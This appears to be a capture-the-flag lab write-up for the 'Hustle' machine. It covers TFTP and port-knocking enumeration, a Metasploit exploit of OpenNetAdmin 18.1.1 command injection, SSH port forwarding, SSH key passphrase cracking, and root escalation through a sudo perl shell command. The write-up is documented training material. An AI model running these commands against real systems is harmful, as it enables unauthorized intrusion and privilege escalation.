# HUSTLE – Cybersecurity Lab

##  Overview

Hustle is a hands-on Linux penetration testing lab focused on network enumeration, UDP service discovery, TFTP enumeration, port knocking, web application exploitation, SSH tunneling, Linux privilege enumeration, and privilege escalation through misconfigured sudo permissions.

The objective was to identify exposed UDP services, retrieve and analyze a configuration file, discover a hidden port-knocking sequence, gain initial access through an OpenNetAdmin vulnerability, identify an internal SSH service, extract and crack an SSH private key passphrase, establish SSH access as the chris user, investigate sudo privileges, and obtain root access.

## Objectives

- Identify network protocols and available services.
- Perform UDP port scanning and service enumeration.
- Enumerate the TFTP service and retrieve configuration files.
- Analyze Brainfuck code to identify hidden information.
- Discover and execute a port-knocking sequence.
- Identify the OpenNetAdmin web application and its version.
- Exploit an unauthenticated command injection vulnerability.
- Obtain initial access to the target system.
- Enumerate locally running services and identify loopback-only SSH.
- Configure SSH remote port forwarding.
- Perform Linux privilege enumeration using LinPEAS.
- Discover SSH private keys and associated usernames.
- Extract SSH private key hashes using ssh2john.
- Crack the SSH key passphrase using John the Ripper.
- Establish SSH access as the chris user.
- Identify misconfigured sudo permissions.
- Perform privilege escalation using Perl.
- Obtain root access and retrieve the final flag.

## Lab Information

| Detail | Information |
|---|---|
| Machine Name | Hustle |
| Hostname | Hustle |
| Target IP | 10.0.0.162 |
| Operating System | Linux |
| Domain | N/A |
| SSH Username | chris |
| SSH Key Passphrase | passw0rd |
| Initial Access | OpenNetAdmin Command Injection |
| External UDP Services | 68, 69 |
| Web Service | HTTP (Port 80, after port knocking) |
| Internal Service | SSH (127.0.0.1:22) |
| Forwarded SSH Port | 222 |
| Privilege Escalation | Sudo Misconfiguration – Perl |
| Final Access | Root |

## Tools Used

- Nmap – Network and port scanning
- TFTP – File retrieval from the TFTP service
- Brainfuck – Configuration file analysis
- Knock – Port-knocking sequence execution
- OpenNetAdmin – Web application enumeration
- Metasploit Framework – Exploitation of command injection
- Python3 – Interactive TTY shell upgrade and HTTP file transfer
- Netstat – Local service enumeration
- SSH – Remote system access
- SSH Port Forwarding – Accessing internal SSH services
- LinPEAS – Linux privilege enumeration
- ssh2john – SSH private key hash extraction
- John the Ripper – SSH passphrase cracking
- Perl – Privilege escalation analysis
- Linux Commands – User and system enumeration

##  Methodology

### 1. Network Enumeration – Nmap

Started with a network protocol scan to identify available protocols on the target.

nmap -sO 10.0.0.162
<img width="2560" height="1600" alt="Screenshot 2026-11-13 160407" src="https://github.com/user-attachments/assets/2287223e-e880-4e2c-ab43-ea4513989742" />

The scan identified ICMP and UDP as open protocols, while TCP and other protocols were closed or filtered.

Performed a UDP scan against the top 100 ports:

nmap -sU 10.0.0.162 --top-port 100
<img width="1272" height="516" alt="Screenshot 2026-11-14 123114" src="https://github.com/user-attachments/assets/c84e2341-708b-4023-a5ba-b19e79299ed1" />

Important findings:

| Port | Service | State |
|---|---|---|
| 68/UDP | DHCP Client | Open/Filtered |
| 69/UDP | TFTP | Open/Filtered |

Port 69 was identified as an interesting service for further enumeration.

### 2. TFTP Enumeration

Enumerated the TFTP service using an Nmap NSE script:

sudo nmap -sU -p 69 --script tftp-enum 10.0.0.162
<img width="1338" height="626" alt="Screenshot 2026-11-13 160930" src="https://github.com/user-attachments/assets/e95877d0-ff39-40f3-90a6-39bdc44d4be7" />

Finding:

- Discovered a file named `config.txt`.
- Identified TFTP as a potential source of configuration information.

Connected to the TFTP service:

tftp 10.0.0.162
<img width="2560" height="1600" alt="Screenshot 2026-11-13 160528" src="https://github.com/user-attachments/assets/5d586dfe-0968-48c5-abda-340aa6929511" />

Retrieved the configuration file:

get config.txt

### 3. Brainfuck Code Analysis

Read the downloaded configuration file:

cat config.txt
<img width="2560" height="759" alt="image" src="https://github.com/user-attachments/assets/88318b2d-8280-484d-ab77-981f96126e47" />

The file contained a sequence of symbols rather than readable text.

Further analysis revealed that the content was written in Brainfuck, an esoteric programming language.

Used an AI tool to trace the Brainfuck program and determine its output.
<img width="2560" height="1600" alt="Screenshot 2026-11-13 160855" src="https://github.com/user-attachments/assets/208ae8f6-433a-4545-8f49-d04287642a7e" />

Program output:

700080009000

Dividing the output into groups revealed the following sequence:

7000 8000 9000

This was identified as a port-knocking sequence.

### 4. Port Knocking

Executed the discovered port-knocking sequence against the target:

knock 10.0.0.162 7000 8000 9000

After completing the sequence, performed another TCP port scan:

nmap -Pn -p- --min-rate 1000 10.0.0.162
<img width="1600" height="610" alt="Screenshot 2026-11-13 161229" src="https://github.com/user-attachments/assets/26bcf15f-ddb7-4e40-8604-099ec3b1d534" />

Finding:

- TCP port 80 became accessible.
- The target exposed an HTTP web application after successful port knocking.

### 5. Web Application Enumeration

Accessed the web application through the browser:

http://10.0.0.162
<img width="2560" height="1600" alt="Screenshot 2026-11-14 122842" src="https://github.com/user-attachments/assets/098cf55c-b42e-4d35-9d53-4a6ccb6ed5bf" />

The webpage was identified as OpenNetAdmin.

Further enumeration identified the application directory:

/ona/
<img width="1205" height="311" alt="Screenshot 2026-12-15 161207" src="https://github.com/user-attachments/assets/f304f9bb-7da8-4456-b542-c0cf85015ef5" />

Accessed the application:

http://10.0.0.162/ona/
<img width="2558" height="1434" alt="Screenshot 2026-11-13 183425" src="https://github.com/user-attachments/assets/149e85f9-f4ce-4304-acf9-7a2ec5ca23ce" />

Identified application version:

OpenNetAdmin 18.1.1

The identified version was associated with an unauthenticated command injection vulnerability.

### 6. Exploitation – Metasploit Framework

Searched the Metasploit Framework for a suitable OpenNetAdmin exploit.

Identified the following module:

exploit/unix/webapp/opennetadmin_ping_cmd_injection

Selected the module:

msfconsole
<img width="2560" height="1600" alt="Screenshot 2026-11-14 122956" src="https://github.com/user-attachments/assets/4d9abd4e-cbbb-4915-bea0-db1a0a0d8ca4" />

search opennetadmin
use exploit/unix/webapp/opennetadmin_ping_cmd_injection

Configured the required target and callback options, including:

- LHOST – Attacker machine IP
- RHOSTS – Target IP
- TARGETURI – OpenNetAdmin application path
<img width="2560" height="1600" alt="Screenshot 2026-11-14 123058" src="https://github.com/user-attachments/assets/485b8f69-55b7-482a-b931-e5db3598d9b6" />

Executed the exploit in the authorized lab environment.

Finding:

- Successfully exploited the OpenNetAdmin command injection vulnerability.
- Obtained a Meterpreter session on the target.
- Gained initial shell access as the web server user.

### 7. Shell Access and TTY Upgrade

Converted the Meterpreter session into a regular shell:

shell

Upgraded the shell to a fully interactive TTY using Python:

python3 -c 'import pty; pty.spawn("/bin/bash")'
<img width="2560" height="1600" alt="Screenshot 2026-11-14 105135" src="https://github.com/user-attachments/assets/6ac79eda-92f6-4422-ab02-3725740e74ce" />

Configured the terminal:

export TERM=xterm

This provided a more interactive shell for further enumeration.

### 8. Internal Service Enumeration

Enumerated locally running services on the compromised target:

netstat -tulnp
<img width="2158" height="806" alt="Screenshot 2026-11-14 105343" src="https://github.com/user-attachments/assets/78a83a1b-8bdb-4dfe-93b7-268e15cf2a9c" />

Finding:

- Identified an SSH service listening on the loopback interface.
- SSH was bound to `127.0.0.1:22`.
- The internal SSH service was not directly accessible through the target's external network interface.

This indicated that SSH port forwarding could be used to access the internal service.

### 9. SSH Remote Port Forwarding

Configured SSH remote port forwarding from the compromised target to the Kali machine.

Executed the following command from the target:

ssh -R 222:127.0.0.1:22 kali@10.0.0.68
<img width="2560" height="1600" alt="Screenshot 2026-11-14 105627" src="https://github.com/user-attachments/assets/400bcc99-be10-4ce9-b750-1a3d84e6281d" />

Here:

- `222` – Port exposed on the Kali machine.
- `127.0.0.1:22` – Internal SSH service on the target.
- `10.0.0.68` – Kali machine IP.

After establishing the connection, the internal SSH service became accessible through port 222 on Kali.

Verified the forwarded port:

nmap 127.0.0.1
<img width="1206" height="548" alt="Screenshot 2026-12-15 161818" src="https://github.com/user-attachments/assets/b701f157-557c-4e0b-8103-8c17f9b66177" />

Finding:

- Port 22 – SSH
- Port 222 – Forwarded internal SSH service

### 10. Linux Privilege Enumeration – LinPEAS

Used LinPEAS to identify possible privilege escalation opportunities.

Transferred `linpeas.sh` to the target and provided execute permissions:

<img width="1152" height="376" alt="Screenshot 2026-11-14 124613" src="https://github.com/user-attachments/assets/77fc8ed1-d0ce-4c1a-a4b0-1612bb895ffc" />

chmod +x linpeas.sh

<img width="2556" height="1136" alt="Screenshot 2026-11-14 121533" src="https://github.com/user-attachments/assets/6bdd5b75-04e7-4cd0-be75-08b1bbaa9581" />

Executed the script:

./linpeas.sh

Finding:

- Discovered the username `chris`.
- Identified an SSH private key belonging to the chris user.
- Located the private key in the user's SSH directory.

<img width="1098" height="1084" alt="Screenshot 2026-11-14 121354" src="https://github.com/user-attachments/assets/9f8c7aba-e87a-4a56-a983-a710a7fd8211" />

The private key was copied to the Kali machine for further analysis.

<img width="2560" height="1600" alt="Screenshot 2026-11-14 123453" src="https://github.com/user-attachments/assets/3d9b232f-c8ca-4087-89fc-a6571565817c" />

### 11. SSH Private Key Analysis

Inspected the extracted SSH private key.


Used the following command to verify whether the key required a passphrase:

ssh-keygen -y -f chris

<img width="1534" height="596" alt="Screenshot 2026-11-14 123517" src="https://github.com/user-attachments/assets/87e03568-71a7-435a-bf17-93d41a5f19df" />

Finding:

- The SSH private key was protected by a passphrase.
- A valid passphrase was required to authenticate as chris.

### 12. SSH Passphrase Hash Extraction – ssh2john

Used ssh2john to extract the private key hash:

ssh2john chris > chris_hash.txt

<img width="2560" height="1600" alt="Screenshot 2026-11-14 121624" src="https://github.com/user-attachments/assets/8eb57c73-83b0-41ef-a3bc-7f63e9c5117d" />

The extracted hash was saved in:

chris_hash.txt

This hash was used for authorized password auditing.

### 13. SSH Passphrase Cracking – John the Ripper

Used John the Ripper with the RockYou wordlist:

john --wordlist=/usr/share/wordlists/rockyou.txt chris_hash.txt

<img width="2560" height="652" alt="Screenshot 2026-11-14 121643" src="https://github.com/user-attachments/assets/31e7b6a8-a1c0-4cfb-8c70-809d252b9304" />

Finding:

Successfully recovered the SSH private key passphrase:

passw0rd

The recovered passphrase allowed the private key to be used for SSH authentication.

### 14. SSH Authentication as chris

Used the extracted private key and recovered passphrase to establish an SSH connection through the forwarded port.

ssh -i chris -p 222 chris@10.0.0.162

<img width="2560" height="560" alt="Screenshot 2026-11-14 121654" src="https://github.com/user-attachments/assets/d613fdab-e2c1-4be0-bad1-d41118b6a02c" />

Successfully obtained SSH access as:

chris

### 15. Sudo Privilege Enumeration

Investigated the sudo privileges available to the chris user:

sudo -l

Finding:

The chris user was permitted to execute the following command with root privileges without requiring a password:

(root) NOPASSWD: /usr/bin/perl

This identified a potentially dangerous sudo misconfiguration because Perl can execute system commands.

### 16. Privilege Escalation Using Perl

Analyzed the security impact of unrestricted root-level Perl execution.

Executed the following command:

sudo perl -e 'exec "/bin/sh"'

<img width="1200" height="230" alt="Screenshot 2026-12-15 162503" src="https://github.com/user-attachments/assets/95a7f273-1357-4634-9b8c-908c33e818c5" />

The command spawned a shell with root privileges.

### 17. Root Access Verification

Verified the effective user identity:

whoami

Output:

root

Successfully obtained root-level access to the Hustle machine.

### 18. Final Flag Discovery

Navigated to the root user's directory:

cd /root

Listed the available files:

ls

Retrieved the final flag:

cat flag.txt

<img width="1330" height="310" alt="Screenshot 2026-11-14 122212" src="https://github.com/user-attachments/assets/fa39479a-0e40-4e32-adbd-47ecfa763a38" />

**Final Flag:**

```text
1ac4675fcb6b7c806b8b678b16da12cd
```

The final flag was successfully retrieved.

## Key Skills Demonstrated

- Network Protocol Enumeration
- UDP Port Scanning
- TFTP Service Enumeration
- Configuration File Analysis
- Brainfuck Code Analysis
- Port Knocking
- Firewall and Network Access Analysis
- Web Application Enumeration
- OpenNetAdmin Vulnerability Identification
- Metasploit Framework
- Unauthenticated Command Injection
- Meterpreter Session Management
- Linux Shell Enumeration
- Python TTY Upgrade
- Netstat Service Enumeration
- SSH Remote Port Forwarding
- Internal Service Access
- LinPEAS Privilege Enumeration
- SSH Private Key Discovery
- ssh2john
- John the Ripper
- SSH Authentication
- Sudo Permission Analysis
- Perl Privilege Escalation
- Linux Root Access Verification
- Security Documentation

##  Security Findings

| Finding | Security Impact |
|---|---|
| Exposed TFTP service | May allow unauthorized retrieval of sensitive configuration files. |
| Information disclosure through configuration file | Reveals information that can expose internal network services. |
| Port-knocking sequence discovery | Allows access to a service protected by the sequence. |
| Vulnerable OpenNetAdmin 18.1.1 | Unauthenticated command injection may result in remote code execution. |
| Internal SSH service exposure through forwarding | Provides access to an internal service after initial system compromise. |
| Exposed SSH private key | May allow unauthorized account access if the key is compromised. |
| Weak SSH key passphrase | Allows offline passphrase recovery through password auditing. |
| Unrestricted sudo access to Perl | May allow privilege escalation to root. |
